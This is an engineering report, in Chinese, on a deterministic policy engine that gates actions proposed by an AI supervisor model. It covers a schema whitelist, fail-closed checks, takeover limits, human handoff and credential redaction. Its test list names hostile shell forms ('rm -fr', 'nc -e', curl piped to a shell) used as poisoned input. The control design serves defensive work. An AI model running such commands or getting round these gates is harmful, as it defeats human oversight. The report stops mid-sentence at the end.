# SUPERVISOR M3 — 受限自动恢复与接管（Action Schema + 确定性 policy engine）

> 工单 M3；前置：df-sup-m2-diagnosis PASS（main `ca7fbc2`）。
> 自检执行日期：2026-12-15（九轮就地修：F1–F4、G1–G4、H1–H3、第四轮白名单
> 口径（用户 2026-12-15 16:13 决定）、第五轮 ds 验收 4 契约修复（2026-12-15 21:25）、
> 第六轮记录层 3 契约修复（2026-12-16 03:28）、第八轮统一分段分类器修复（2026-12-16，
> 06:11 + 07:19 ds 验收阻断合并；第七轮实现未落地、06:11 阻断原样）、第十一轮记录层
> 自由文本不落盘（用户 2026-12-16 10:07 决定；第十轮实现超时未落地、未改任何文件）；
> 报告文件名按工单固定为 20261214）。
> **来源标注**：本报告全部执行证据来自隔离自检（`py_compile` +
> `tests/test_supervisor_actions.py`，186 项＝前六轮 166 项（其中 38 项
> 第四轮按白名单口径就地改写，第四轮新增 19 项、第五轮新增 12 项、第六轮
> 新增 14 项，条数史见第十一/十七/十八节）+ 第八轮新增 12 项（06:11 + 07:19
> 合并验收后统一分类器回归；第七轮实现未落地、条数不变）+ 第十一轮新增 8 项（自由
> 文本不落盘哨兵回归，见第二十节）；
> handler 全部为注入的模拟 handler，诊断结果为 `simulated: True` 的 fixture）。
> 无真实模型/网络/教师调用，未触碰真实 Store。全量双模 / D1-D2 / 冻结审计由
> 验收窗口执行，本报告不含其数字（历史验收实测见第十节，以验收窗口实测为准）。

## 一、结论（结论先行）

- 新增 `data_factory/supervisor_actions.py`：版本化（`supervisor-action-v1`）
  有限 Action Schema（11 种 kind）+ 确定性 policy engine
  （`validate_action` / `evaluate_action` / `execute_action`，均为纯函数、
  不执行）+ 记录层（`sanitize_record`）与记录标注
  （`_action_record_annotations` / `_annotate_free_text`）。
- **白名单契约（第四轮口径，用户 2026-12-15 16:13 决定）**：policy 只接受
  schema 内结构化字段与枚举——顶层字段集精确（未知字段 fail-closed 拒绝、
  永不忽略），`action_kind` 限 11 种 kind 枚举（未知枚举拒绝），scope 键
  白名单（`batch_id`/`task_id`/`attempt_id` 的非空子集，值为非空 str），
  任一层级类型不符 fail-closed 拒绝（非字符串键返回 `{valid: False,
  problems: [...]}` 且永不抛异常，第五轮修复）。自由文本（`reason` 与
  scope 值的文本内容）**永不参与执行决策、永不传 handler**：handler 只收到
  校验后的结构化子集 `{version, action_kind, evidence_refs}`（scope 键值同样
  不进 handler_action；state 为调用方受信状态、原样传入）。
- **黑名单文本扫描降级为记录层标注**：自由文本中的 Shell/源码补丁/密钥/私有
  Oracle 文本形态，以及关闭正式通道的请求短语（正式准入/训练/导出、改冻结
  协议/wire 格式、降 Validator-Oracle 标准），命中**只标注
  `receipt.annotations`，不改变 allow/deny 决策、不阻断受理**；文本形态变体
  （旗标/参数/换行、`=`/`:` 分隔符等价、连字符/下划线拼写、填充词等）不再是
  拒绝理由，只影响标注命中。
- **字段名层与记录层不放松**：任一层级出现 Shell/补丁/凭证/私有 Oracle/伪造
  权限**字段名**（`_FORBIDDEN_FIELD_GROUPS` 五组，递归扫描）仍在
  `validate_action` 拒绝；记录层 `sanitize_record` 剥离非白名单顶层字段、
  递归剥离禁止字段名（含 `expected_*` 前缀族）；自由文本（`reason`、
  scope 值内容、`result` 内字符串值、`reasons`）**不落盘**（用户 2026-12-16
  10:07 决定）：一律替换为不可逆摘要（`_free_text_summary`：
  sha256 digest + 长度 + 通用类别），原文永不落盘；既有脱敏/分类机制
  保留作纵深防御与凭证形态类别判定（见 3b 节、第二十节）。
- **此前 fail-open 修复保持 fail-closed（未回退）**：state/预算/接管计数与
  上限/batch-task-attempt 标识/升级名单存在但畸形 → deny（与 kind 无关、不
  重置、不跳过）；state 本身非 dict（None/list/str/int）→ deny 且 handler
  零调用（绝不静默转空 dict，第五轮修复）；scope 缺绑定或值不符 → deny；证据摘要陈旧（与当前摘要不
  符）→ deny；预算不足/接管达上限/checkpoint 恢复后重复升级 → deny（畸形与
  预算不足类 deny 的 reasons 带 “handoff to human recommended” 转人工建议）；
  `RECOMMEND_PROMOTION` 永远只产出建议，本模块自身绝不触发
  `primitive_ingest.promote`（不 import 它，仅证明模块自身不触发；晋升是否
  实际执行由调用方注入的 handler 负责）；deny → handler 零调用；handler 缺失
  → escalate_human（不猜执行）；handler 异常 → deny、无隐藏重试。
- 模块不 import subprocess / os.system，不写 Store 历史，不改源码，不读
  wall clock，不读 `configs/.env`；接管段轨迹标注口径同 M2
  （`source=supervisor_takeover`，交还边界保留，高级模型修复不冒充原教师独立
  完成）；回执 `training_eligible` 恒 False。
- 对 BIR/BCS 机制的改动：**无**（未触冻结协议、Validator、Oracle、coverage
  口径）。
- 自检：`py_compile` 通过；定向测试 186/186 OK（常模与 `-O` 模均通过，
  2026-12-16 第十一轮协调者实测；其中 38 项为第四轮按口径改写、19 项为第四轮新增、
  12 项为第五轮新增、14 项为第六轮新增、12 项为第八轮新增、8 项为第十一轮新增，逐条见第十一、
  十七、十八、十九、二十节）。

## 二、Action Schema（`data_factory/supervisor_actions.py`）

- `ACTION_SCHEMA_VERSION = 'supervisor-action-v1'`（L119）
- `ACTION_KINDS`（L121）：11 种 kind
- 顶层字段集精确（不多不少）：`version` / `action_kind` / `scope` /
  `evidence_refs` / `reason`（`_REQUIRED_FIELDS`，L147）。缺字段、多字段
  （含自造 `authority` / `human_reviewer` / shell / patch / 密钥 / Oracle
  字段）一律拒绝（fail-closed，未知字段永不忽略）。
- `action_kind` 必须是 `ACTION_KINDS` 枚举之一（未知枚举值拒绝）。
- `scope`：非空 dict，键只能是 `batch_id` / `task_id` / `attempt_id` 的
  非空子集，值为非空 str（`_ALLOWED_SCOPE_KEYS`，L161）。**白名单口径下
  scope 值的文本内容不参与决策、不进 handler、不落盘**（只以摘要落盘，见
  3b 节、第二十节）；类型问题 problems 指明来源字段（如 `scope.attempt_id`）。
  正常 batch/task/attempt id（含 `task-0123` 这类形态）照常通过。
- `evidence_refs`：非空 list，每一项必须是 64 位十六进制摘要
  （`common/schema.digest` 同形态，`_DIGEST_PATTERN` L155）；原文/原始载荷
  不算引用。
- `reason`：非空字符串；**其文本内容不在决策中被检查**（白名单口径）；记录
  层标注/脱敏由 `_annotate_free_text` / `sanitize_record` 负责。
- 字段名递归扫描（`_scan_forbidden_fields`，L846，`validate_action` 内执行）：
  任一层级的 `_SHELL_FIELD_KEYS`（L161）/ `_PATCH_FIELD_KEYS`（L165）/
  `_CREDENTIAL_FIELD_KEYS`（L169，为 M1/M2 键集超集，第五轮增
  `secret_key` / `aws_secret_access_key`）/
  `_ORACLE_PRIVATE_FIELD_KEYS`（L174）/ `_AUTHORITY_FIELD_KEYS`（L178）
  字段名一律拒绝（`_FORBIDDEN_FIELD_GROUPS`，L183）。这是“字段名白名单
  拒绝”，不是文本扫描。

| kind | 适用粒度（scope 建议） | 权限要求（state.permissions 显式 True） | 耗模型预算 | 说明 |
|---|---|---|---|---|
| RETRY | task/attempt | 无（受预算检查） | 是 | 诊断后重试；attempt 已在 escalated_attempt_ids 时拒（checkpoint 恢复防重复升级） |
| REPLAN | task/attempt | 无（受预算检查） | 是 | 重规划；非升级类，不受防重复升级守卫约束 |
| RETRIEVE | task | 无 | 否 | 重新检索 |
| TAKEOVER | task/attempt | `supervisor_takeover` + 接管上限 | 是 | 高级模型接管；回执 source=supervisor_takeover，含 handback 边界说明 |
| DEFER | batch/task | 无 | 否 | 延后 |
| QUARANTINE | batch/task/attempt | `quarantine` | 否 | 隔离证据/任务 |
| REQUEST_EVIDENCE | task/attempt | 无 | 否 | 请求补充证据 |
| RECOMMEND_PROMOTION | 候选级（以 batch/task 记范围） | 无 | 否 | 只记录建议；绝不触发 promote；正文含正式准入/训练/导出请求形态时仅记录标注（白名单口径） |
| PAUSE_BATCH | batch | `pause_batch` | 否 | 暂停批次 |
| ESCALATE_HUMAN | 任意 | 无 | 否 | engine 直接处理，回执即人工交还记录；永不调用 handler |
| REPORT_DEFECT | batch/task | 无 | 否 | 记录缺陷 |

## 三、policy engine 核查清单（`evaluate_action`，L512，按序）

`state` 本身非 dict（None/list/str/int）→ **fail-closed deny**（reasons
说明 state 畸形、执行路径 handler 零调用），绝不转空 dict（第五轮修复）。
下述第 2–7 项的 **state 字段畸形检查**全部先于 kind 相关检查执行、
**与 action kind 无关**（第三轮总原则 (a)）：缺失键静默走文档化默认，
存在但畸形一律 **fail-closed deny** 并在 reasons 说明，绝不静默重置/跳过
（逐字段口径见第十五节）。

1. `validate_action`（L429）：版本/字段集精确/kind 枚举/scope（键白名单 +
   值类型）/证据摘要形态/reason 非空 + 字段名递归扫描 → 不合规即 deny。
   **不读取 reason/scope 值的文本内容（白名单口径）。**
2. scope 绑定：对 state 提供的每个 `batch_id`/`task_id`/`attempt_id`：
   存在但非非空 str → **fail-closed deny**（不重置、不跳过校验，第二轮 G3）；
   存在且合法 → scope 对应字段必须与之相等，**scope 缺该字段与不等均
   deny**（动作必须绑定当前 batch/task/attempt，未绑定即 fail-open；与第一轮
   “升级名单非空 + 缺 attempt_id deny”同源，未回退）；state 未提供该键 →
   不检查，静默默认（既有行为）。
3. 证据摘要陈旧性：`state.current_evidence_digest` **存在时**须为合法 64 位
   摘要（存在但畸形 → **fail-closed deny**）；此时 `evidence_refs` 中任一引用与
   之不符即 deny（stale evidence，不再只要求“包含”）；键缺失 → 静默跳过。
4. 剩余预算：`state.budget` **存在但非 dict → fail-closed deny（对全部 kind
   一律，第二轮 G1，既有用例未破）**；`budget.calls_remaining` /
   `tokens_remaining` **存在但非 int / 为 bool / 为负 → fail-closed deny
   （对全部 kind 一律）**（字符串 `'0'` 第一轮已修，第二轮补 bool 与负数自查）；
   合法计数 <1 → deny（仅 RETRY/REPLAN/TAKEOVER，`_MODEL_CALL_KINDS` L400，
   口径同 `ModelBudget.remaining`）；键缺失静默跳过。
5. 权限标记：TAKEOVER/QUARANTINE/PAUSE_BATCH（`_PERMISSION_REQUIRED`，L392）
   须 `state.permissions` 显式 True，否则 deny；`permissions` 存在但非 dict、
   或任一标记非 bool → fail-closed deny（对全部 kind 一律，第三轮 H2）。
6. 接管上限：TAKEOVER 时 `takeover_count >= takeover_limit` 即 deny；
   **`takeover_count` / `takeover_limit` 存在但畸形（非 int、bool、count<0、
   limit<1）→ fail-closed deny，不重置为默认（第二轮 G2）**；仅缺失才回退
   默认 `DEFAULT_TAKEOVER_LIMIT = 1`（L411，可经 state 覆盖）。
7. checkpoint 恢复防重复升级（`_ESCALATION_KINDS` RETRY/TAKEOVER，L403）：
   `escalated_attempt_ids` **存在但非 list/tuple/set/frozenset 形态，或任一
   元素非非空 str → fail-closed deny**（元素级校验第三轮 H2 补，与 kind
   无关）；名单非空且 scope 缺 `attempt_id` → deny（无法证明不是已升级
   attempt）；`attempt_id` 存在且在名单内 → deny；存在且不在名单内 →
   allow；REPLAN 等非升级类不受守卫约束（守卫本身只作用于 RETRY/TAKEOVER，
   畸形检查不）。
8. **自由文本不参与决策（第四轮白名单口径）**：`evaluate_action` 不扫描
   `reason` 与 scope 值的文本内容；此前“关闭正式通道/改冻结协议/降标准”
   文本扫描（第三轮 H3 口径，`_FORBIDDEN_REQUEST_PATTERNS` L300 +
   `_REQUEST_EXACT` L293）降级为**记录标注**（3b 节），不再产生
   deny/escalate_human；文本形态变体（填充词、`=`/`:` 分隔符、旗标/参数/
   换行等）不再是拒绝理由。

返回 `{"decision": "allow"|"deny", "reasons": [...], "action_kind": ...}`
（`escalate_human` 由执行路径产生，如 handler 缺失，见 3b 节）；纯函数，
不执行动作，不改入参。

## 3b、记录层与记录标注（白名单口径，第四轮）

- `execute_action`（L728）返回的所有回执（deny/allow/escalate_human/handler
  异常）统一经 `sanitize_record`（L906）：
  - 顶层字段白名单 `_RECORD_ALLOWED_FIELDS`（L343：version / action_kind /
    scope / evidence_refs / reason / decision / source / result / reasons /
    training_eligible / handback / annotations），非白名单顶层字段剥离并
    标注（禁止类用通用类别标注、不拼原始字段名，
    `_annotate_stripped_top_field` L951）；
  - 禁止字段名（五组精确集合 + `expected_*` 前缀族 + 第六轮分段式凭证
    分类，`_forbidden_key_label` L1067）在保留值内**递归**剥离（含
    handler 返回值 `result` 内部），`_sanitize_value` L1091、
    `_is_forbidden_key` L1106；键名归一化后判定（`_normalize_key_name`
    L1026：小写、连字符/空格归一为下划线、赋值形态键取名字部分），按序判
    定：五组精确集合保留既有成员（第五轮凭证键集增 `secret_key` /
    `aws_secret_access_key`，L177，既有拒绝不放宽）→ `expected_*` 前缀
    族 → 分段式凭证分类（`_classify_key_segments` L1249：任一分段 ∈
    {secret, password, passphrase, credential(s), authorization}，或相邻
    分段对 ∈ {api key, access key, private key, secret key, auth token,
    bearer token, access token, refresh token}；允许前置分段，
    `token_budget` / `secretary` 不误剥）；`validate_action` 字段扫描
    （`_scan_forbidden_fields` L890）与记录层共用同一分类函数、口径一致；
    被剥离字段的标注只用通用类别名、不拼原始字段名（防凭证赋值形态随
    标注落盘）；正常计数类字段（calls/tokens 预算计数等）不误剥；
  - **脱敏口径（实际采用：脱敏/redaction，非截断、非整段拒绝）**：字符串值
    依次匹配 4 条模块级脱敏正则（`_AUTH_SCHEME_ASSIGNED` L401、
    `_BARE_AUTH_SCHEME` L405、`_SK_KEY_MATERIAL` L411、`_CREDENTIAL_ASSIGNMENT`
    L417，**全部大小写不敏感、值整体吃掉**——带引号值 `“…”` / `'…'` 也整体吃掉、不留半截值；值语法
    `_REDACT_VALUE` L388、分隔符语法 `_REDACT_SEPARATOR` L389（`:=`/`=`/
    `:`，两侧可有空格））：
    ① 私有 Oracle `expected` + 一至多个 `_`/`-` 连接分段（不含空格，
    诊断文本 `expected behavior: x` 不受影响）的赋值形态（覆盖
    `expected_output=42` / `expected-output=42`）；② 认证方案式
    `(authorization: )?Bearer/Basic <value>`（方案跨度 + 值整体吃掉，
    覆盖 `Authorization: Bearer "…"` / `Authorization: Basic …`）；
    ③ `sk-` 密钥材料（多段连字符连段整体吃掉，如 `sk-proj-…`）；④ 凭证键
    赋值式（泛化语法，L417–L423：可选引号键 + 分隔符 + 值，键先经共享
    分类器 `_classify_key_segments` L1249 判定：任一分段 ∈ `_CREDENTIAL_KEY_SEGMENTS`
    L1174（secret / password / passphrase / credential(s) / authorization）、或相邻
    分段对 ∈ `_CREDENTIAL_KEY_PAIRS` L1178（api key / access key / private key /
    secret key）、或 token / bearer 分段处于非首位或唯一分段（`_CREDENTIAL_TAIL_WORDS`
    L1185）、或 `expected` 首分段 + 至少一段（私有 Oracle 族）；仅分类命中才脱敏、且从
    右起第一个可分类键分段起点开始（`_classified_assignment_start` L1336），
    `_`/`-`/空格连接等价、大小写不敏感，允许前置分段——覆盖
    `api_key := …`、`AWS-SECRET-ACCESS-KEY=…`、`{"api_key": "…"}`、
    `access_key=…`、`Password=…`、`api_key="…"` 等形态；须赋值式才
    命中，`token budget` / `secretary` 等不误伤）。
    命中跨度统一替换为 `[REDACTED]`（`_REDACTION` L366），**原值永不
    落盘（半截值亦不落盘）**；第十一轮起自由文本本身不落盘、只落摘要（见
    第二十节），本脱敏机制保留作纵深防御（外部标注串脱敏）与凭证形态类别
    判定（`_free_text_summary` 的 label）；命中即追加 “redacted before
    persistence” 标注（`_redact_string` L1352）。
- 记录标注 `_action_record_annotations`（L860）/ `_annotate_free_text`
  （L884）：对 reason 与 scope 全部字符串值按前三轮黑名单形态扫描
  （`_FORBIDDEN_TEXT_GROUPS` L214 / `_FORBIDDEN_TEXT_PATTERNS` L224，
  Shell/补丁/密钥/私有 Oracle 文本形态；`_FORBIDDEN_REQUEST_PATTERNS` L300 +
  `_REQUEST_EXACT` L293，关闭正式通道请求短语；F2/G4/H1/H3 三轮的形态正则与
  `_FILLER_WORDS`（L279，36 词）填充词口径原样保留，细节见第十四、十五节），
  **命中只追加 `receipt.annotations`（“record annotation only, no execution
  decision impact”），不改变 allow/deny，不阻断受理**。
- 执行路径：deny → **handler 零调用**（handler 查找前直接返回）；
  `ESCALATE_HUMAN`（`_HANDLERLESS_KINDS`，L407）engine 内建处理，回执即人工
  交还记录（`result.human_handoff_requested=True`），即使注册了 handler 也
  不调用；handler 缺失/不可调用 → **escalate_human**（不猜执行）；handler
  只收到校验后的结构化子集 `{version, action_kind, evidence_refs}`——
  自由文本 `reason` 与 scope 键值**永不传给 handler**（state 为调用方受信
  状态、原样传入）；handler 异常 → deny 回执
  （`common/feedback.failure` envelope），**无隐藏重试**；成功 TAKEOVER 回执
  另携 `handback`（第五节）。

## 四、禁止事项 → 校验点（文件 + 符号）

| Supervisor 禁止事项 | 校验点（`data_factory/supervisor_actions.py`） |
|---|---|
| 任意 Shell | 字段名层：`_SHELL_FIELD_KEYS`（L161）字段名递归扫描于 `validate_action` 拒绝；文本形态层：降级为记录标注（`_annotate_free_text` L884，`_SHELL_TEXT_MARKERS` L196 + `_FORBIDDEN_TEXT_PATTERNS` L224 的管道到 shell/curl-wget 带 URL/chmod 模式形态正则，命中只标注、不改决策）；执行层：`execute_action` 永不执行 shell，不 import subprocess/os.system |
| 改冻结协议 | 模块无协议写路径；自由文本命中协议/wire 格式变更短语（`_FORBIDDEN_REQUEST_PATTERNS` L300 / `_REQUEST_EXACT` L293，词序形态允许填充词，第三轮 H3 形态口径保留）→ **仅记录标注，不改决策**（测试 `test_change_frozen_protocol_request_text_not_in_handler` L437 断言 allow、handler 只收 `{version, action_kind, evidence_refs}`、标注命中） |
| 降 Validator/Oracle 标准 | 无写路径；自由文本命中降标准/降阈值短语 → **仅记录标注**（测试 `test_lower_validator_threshold_request_text_not_in_handler` L459）；私有 Oracle 字段名经 `_ORACLE_PRIVATE_FIELD_KEYS`（L174）拒绝，`expected_*` 字段名记录层剥离（`_forbidden_key_label` L963），自由文本 `expected_*` 赋值形态脱敏（`_CREDENTIAL_ASSIGNMENT` L417 经共享分类器） |
| 改历史证据 | 模块不 import Store、不写任何频道；`evidence_refs` 只收摘要（`_DIGEST_PATTERN` L155）；任一引用与当前摘要不符（stale）→ deny |
| 自造 HumanReviewer | `_AUTHORITY_FIELD_KEYS`（L178）拒绝 authority/human_reviewer 等字段（含顶层精确字段集检查）；`promote` 永不被本模块调用（不 import `primitive_ingest`） |
| 自行批准正式准入 | `RECOMMEND_PROMOTION` 只经注入 handler 记录建议；本模块不 import `primitive_ingest`、自身绝不触发 `promote`（测试 spy 断言 `promote` 零调用，仅证明模块自身不触发）；晋升是否实际执行由调用方注入的 handler 负责（第七节责任边界） |
| 擅自训练/正式导出 | 模块无训练/正式导出执行路径；自由文本命中正式准入/训练/导出/开始训练/安装 primitive 等短语（`_FORBIDDEN_REQUEST_PATTERNS` L300 / `_REQUEST_EXACT` L293）→ **仅记录标注，不改决策**；所有回执 `training_eligible` 恒 False；正式准入、训练准入、正式导出保持关闭（调用方责任边界同 `RECOMMEND_PROMOTION` 行） |
| 访问密钥或私有 Oracle 期望值 | 字段名层：`validate_action` 递归扫描（`_scan_forbidden_fields` L890）与记录层共用同一分类器（`_forbidden_key_label` L1067）：键名归一化（`_normalize_key_name` L1027：小写、连字符/空格归一、赋值形态键取名字部分）后按序判定——五组精确集合（凭证集 `_CREDENTIAL_FIELD_KEYS` L177，第五轮增 `secret_key` / `aws_secret_access_key`，既有拒绝不放宽）+ `expected_*` 前缀族 + 分段式凭证分类（`_classify_key_segments` L1249：分段/相邻分段对命中即凭证类，token / bearer 非首位或唯一分段、`expected` 首分段 + 附加段为私有 Oracle 族，`token_budget` / `secretary` 不误剥）；记录层：凭证/Oracle 字段名在保留值内递归剥离（含 handler 返回值 `result` 内部，通用类别标注不拼原始字段名，防凭证赋值形态随标注落盘）、自由文本凭证/认证方案/`sk-`/私有 Oracle 赋值形态脱敏（`_AUTH_SCHEME_ASSIGNED` L401 / `_BARE_AUTH_SCHEME` L405 / `_SK_KEY_MATERIAL` L411 / `_CREDENTIAL_ASSIGNMENT` L417：4 条全大小写不敏感、值整体吃掉——泛化赋值式（可选引号键 + `:=`/`=`/`:` 分隔符 + 值，前置分段允许、`_`/`-`/空格等价，覆盖 `api_key := …` / `AWS-SECRET-ACCESS-KEY=…` / `{"api_key": "…"}` / `access_key=…` / `Password=…` / `api_key="…"`）、`Authorization: Bearer/Basic <value>`（带引号值整体吃掉）、`sk-` 多段密钥材料整体、`expected-*` Oracle 赋值形态，原值永不落盘（半截值亦不落盘）；模块不读 `configs/.env` |
| 自动改生产源码 | `_PATCH_FIELD_KEYS`（L165）字段名拒绝；补丁文本形态降级为记录标注（`_PATCH_TEXT_MARKERS` L202 + 补丁头正则，L224）；`execute_action` 只调注入的确定性 handler，不写源码 |
| 猜测执行 | `execute_action`（L728）：handler 缺失/不可调用 → escalate_human；handler 异常 → deny + `common/feedback.failure` 回执，无隐藏重试；state 安全字段存在但畸形（digest/预算与计数/接管计数与上限/batch-task-attempt 标识/升级名单，及 state 本身非 dict，第五轮修复）→ fail-closed deny，不猜、不重置（`evaluate_action` L512） |

## 五、接管与交还边界

- 成功 TAKEOVER 回执携带 `handback = HANDBACK_NOTE`（L418，确定性文本）：
  接管段标 `source=supervisor_takeover`；接管在任务终态或 checkpoint 恢复时
  结束；交还边界在轨迹中保留；高级模型修复**不是**原教师的独立完成；交还后
  原教师通道继续、Supervisor 仅观察/审核；正式准入、训练准入与正式导出保持
  关闭（`training_eligible=False`）。
- 成功接管后由调用方递增 `state.takeover_count`；达上限后后续 TAKEOVER 一律
  deny 并在 reasons 中给出 handoff-to-human 建议。
- `ESCALATE_HUMAN` 为 engine 内建处理：回执即人工交还记录
  （`result.human_handoff_requested=True`），即使注册了 handler 也不调用。
- state 畸形、预算不足等 deny 的 reasons 带 “handoff to human recommended”
  转人工建议（转人工优先口径，见第三节第 2–7 项）。

## 六、轨迹标注口径（同 M2）

- 取值域为 M2 `supervisor_diagnosis.TRAJECTORY_SOURCES`；接管段
  `source=supervisor_takeover`（取自成功回执的 `source`）。
- 测试 `test_takeover_handback_stays_on_m2_labeling_caliber` 将接管回执字段
  送入 `label_trajectory` 验证兼容；接管段误标 `teacher` 仍抛 ValueError
  （M2 原约束不变）。
- 训练准入与正式导出关闭：所有回执 `training_eligible=False`。

## 七、AI 只提动作 / 确定性执行

- 模型（普通/高级）的产物只是符合本 Schema 的普通 dict 动作提案；
  `evaluate_action` 是确定性 policy engine，模型不参与 allow/deny 判定；
  `execute_action` 只执行调用方注入的确定性工具/既有入口包装
  （`handlers[kind]`）。
- **白名单口径（第四轮）**：自由文本（`reason`、scope 值内容）不落盘：永不参与决策、永不传 handler（handler 只收结构化子集
  `{version, action_kind, evidence_refs}`，scope 键值同样不进 handler
  action；state 为调用方受信状态、原样传入）；文本含 Shell/凭证/补丁/
  正式通道请求形态只产生记录标注，不阻断动作受理。
- 所有回执 `training_eligible=False`；正式训练准入/导出保持关闭。
- 责任边界（如实写明）：本模块不 import `primitive_ingest`、从不调用
  `promote`——这仅证明**模块自身**不触发 promote；`RECOMMEND_PROMOTION` 及各
  kind 的 handler 由调用方注入（确定性工具/既有入口包装），其是否导致实际
  晋升/准入或打开正式通道属调用方责任，不在本模块保证范围；测试的
  `promote` spy 零调用断言仅针对模块层面，不夸大。

## 八、对 BIR/BCS 机制的改动

- 无：未触冻结协议（BIR v0.2 / BCS v0.1 / Primitive v0.2）、Validator、
  Oracle、coverage 口径；未改认证、证据、正式数据准入标准。第四轮口径变更
  只涉及本模块自身的守卫形态（黑名单文本扫描 → 白名单结构化字段 + 记录
  标注），不是放宽任何验收标准。

## 九、改动清单

| 文件 | 内容 |
|---|---|
| `data_factory/supervisor_actions.py`（新增，1125 行；本表行号为第四轮 959 行版位置，第五/六轮后整体偏移，以符号为准） | L109 `ACTION_SCHEMA_VERSION`；L111 `ACTION_KINDS`（11 种）；L137 精确字段集；L141 scope 键；L145 摘要形态；L151–L172 五组禁止字段名（`_FORBIDDEN_FIELD_GROUPS`）；L185–L213 文本形态标记/正则（**降级为记录标注用**）；L268 `_FILLER_WORDS`（36 词）；L280 `_REQUEST_JOIN`；L282 `_REQUEST_EXACT`；L289 `_FORBIDDEN_REQUEST_PATTERNS`（词序形态，保留供标注）；L332 `_RECORD_ALLOWED_FIELDS` 记录层字段白名单；L342 `_REDACTION`；L417 `_CREDENTIAL_ASSIGNMENT`（4 条脱敏正则之一）；L371 高危 kind 权限表；L379 耗预算 kind；L382 升级类 kind；L386 免 handler kind；L390 `DEFAULT_TAKEOVER_LIMIT=1`；L397 `HANDBACK_NOTE`；L408 `validate_action`（结构化 schema + 字段名递归扫描，不读自由文本内容）；L479 `evaluate_action`（scope 绑定/陈旧证据/畸形字段 fail-closed 与 kind 无关/防重复升级，**自由文本不参与决策**）；L683 `execute_action`（deny 零 handler 调用/handler 缺失 escalate_human/handler 只收结构化子集/无隐藏重试/回执统一过 `sanitize_record`）；L802 `_scan_forbidden_fields`；L816 `_action_record_annotations`；L840 `_annotate_free_text`（只标注）；L862 `sanitize_record`（记录层白名单 + 剥离 + 脱敏）；L904/L913/L927/L942/L951 记录层辅助 |
| `tests/test_supervisor_actions.py`（新增，1575 行，166 项＝前三轮 121 项 + 第四轮新增 19 项 + 第五轮新增 12 项 + 第六轮新增 14 项） | 定向 166 项全部通过（常模与 `-O` 模）；其中 38 项第四轮按白名单口径改写（条数不变、断言方向按口径调整），19 项为 `TestRound4WhitelistRegressions` 新增（白名单回归），12 项为 `TestRound5Regressions` 新增（ds 验收 4 契约回归），14 项为 `TestRound6Regressions` 新增（记录层 3 契约回归，L1439 起）；逐条见第十一、十六、十七、十八节 |
| `reports/data_factory/SUPERVISOR_M3_ACTIONS_20261214.md`（新增） | 本报告（本轮与当前实现逐条对齐，见第十六节） |

## 十、验收数据（本单自检；全量数字由验收窗口产出）

- `py_compile`：`data_factory/supervisor_actions.py`、
  `tests/test_supervisor_actions.py` 均通过（2026-12-16 第六轮实测）。
- 定向自检（本轮实测）：`.venv-df/bin/python -m unittest tests.test_supervisor_actions`
  → Ran 186 tests, **OK**（skipped=0）；
  `.venv-df/bin/python -O -m unittest tests.test_supervisor_actions` → 同 186 项
  **OK**（2026-12-16 第十一轮协调者实测）。
- 全量双模、D1/D2、冻结审计：本单按规则不跑，留验收窗口执行。全量数字
  **以验收窗口实测为准**；历史验收实测记录（双模，skipped=1 为 DF_T21）：
  第二轮（targets 71 项）771，第三轮（targets 93 项）793，第五轮（targets
  152 项）852、第六轮（targets 166 项）866（2026-12-16 07:19 验收实测）；
  本轮 targets 186 项（第八轮 178 + 第十一轮新增 8；第十轮实现超时未落地、条数不变），
  全量预期 886＝700+186，以验收窗口实测为准。旧版报告的
  “821（700+121）”“852（700+152）”为历史轮次预期，均以验收窗口实测为
  准，不再引用。
- 行数实测（第十二轮 `wc -l`）：模块 1382 行、测试 1914 行、本报告
  1038 行。

## 十一、测试改动清单（无瞒报）

- 累计（历史，详见第十三–十五节）：新增（初版）55 项；新增（第一轮就地修
  F1–F4）16 项；新增（第二轮就地修 G1–G4）22 项；新增（第三轮就地修 H1–H3）
  28 项——累计 121 项。
- **本轮（第四轮，白名单口径，用户 2026-12-15 16:13 决定）新增 19 项**
  （`TestRound4WhitelistRegressions`，tests/test_supervisor_actions.py L1006
  起，均模拟 handler / 隔离 state，无真实 Store/网络/模型调用）：
  1. `test_poison_reason_text_decision_same_as_plain`（L1026）：7 条投毒文本
     （`rm -fr`/`bash -lc`/`python3 -c`/`nc -e`、curl 管道到 shell、大写环境
     凭证赋值、补丁头）入 reason，决策与正常动作相同且 reasons 为空；
  2. `test_poison_scope_text_decision_same_as_plain`（L1036）：同 7 条文本入
     scope 值，决策与正常相同；
  3. `test_execute_handler_receives_no_free_text_reason_retry`（L1046）：RETRY
     带 Shell+管道文本 reason，handler 只收结构化子集（无 reason），回执
     `training_eligible=False`；
  4. `test_execute_handler_receives_no_free_text_reason_takeover`（L1066）：
     同上 TAKEOVER 版（`source=supervisor_takeover`）；
  5. `test_unknown_field_denied_no_handler_call`（L1083）：未知字段 `note`
     fail-closed deny 且 handler 零调用；
  6. `test_unknown_enum_denied_no_handler_call`（L1098）：未知 kind
     `AUTO_APPROVE` fail-closed deny 且 handler 零调用（即使注册了同名
     handler）；
  7. `test_field_type_mismatch_denied_no_handler_call`（L1113）：scope 值类型
     不符（`batch_id=7`）deny 且 handler 零调用；
  8. `test_sanitize_record_strips_credential_field`（L1128）：凭证字段名
     `api_key` 被剥离并标注；
  9. `test_sanitize_record_strips_oracle_expected_field`（L1136）：
     `expected_output` 字段名（`expected_*` 前缀族）被剥离并标注；
  10. `test_sanitize_record_strips_nested_credential_field`（L1144）：嵌套
      （handler result 内）凭证字段名递归剥离；
  11. `test_sanitize_record_strips_non_whitelist_field`（L1153）：非白名单
      顶层字段剥离并标注；
  12. `test_sanitize_record_redacts_credential_in_free_text`（L1159）：
      `api_key=abc123` 脱敏为 `[REDACTED]`，原值不落盘；
  13. `test_sanitize_record_redacts_env_credential_in_free_text`（L1167）：
      大写环境赋值（`AWS_SECRET_ACCESS_KEY=…`）脱敏；
  14. `test_sanitize_record_redacts_oracle_expected_value`（L1174）：
      `expected_output=42` 脱敏；
  15. `test_sanitize_record_keeps_normal_free_text`（L1181）：正常自由文本
      原样保留、无标注；
  16. `test_sanitize_record_does_not_mutate_input`（L1189）：不改入参；
  17. `test_execute_receipt_redacts_credential_in_reason`（L1196）：回执
      `reason` 内凭证值脱敏；
  18. `test_execute_receipt_annotation_flags_shell_form`（L1207）：Shell 形态
      只产生 “annotation only” 标注，决策仍 allow；
  19. `test_structured_kinds_dispatched_with_no_free_text_to_handler`
      （L1220）：8 个 kind 按序分派，handler 一律收不到 reason。
- **改写既有用例 38 项**（均为“自由文本形态 → 执行层拒绝/升级”断言，按白
  名单口径改写为“自由文本不参与决策、仅记录标注”；条数不变，原断言内容
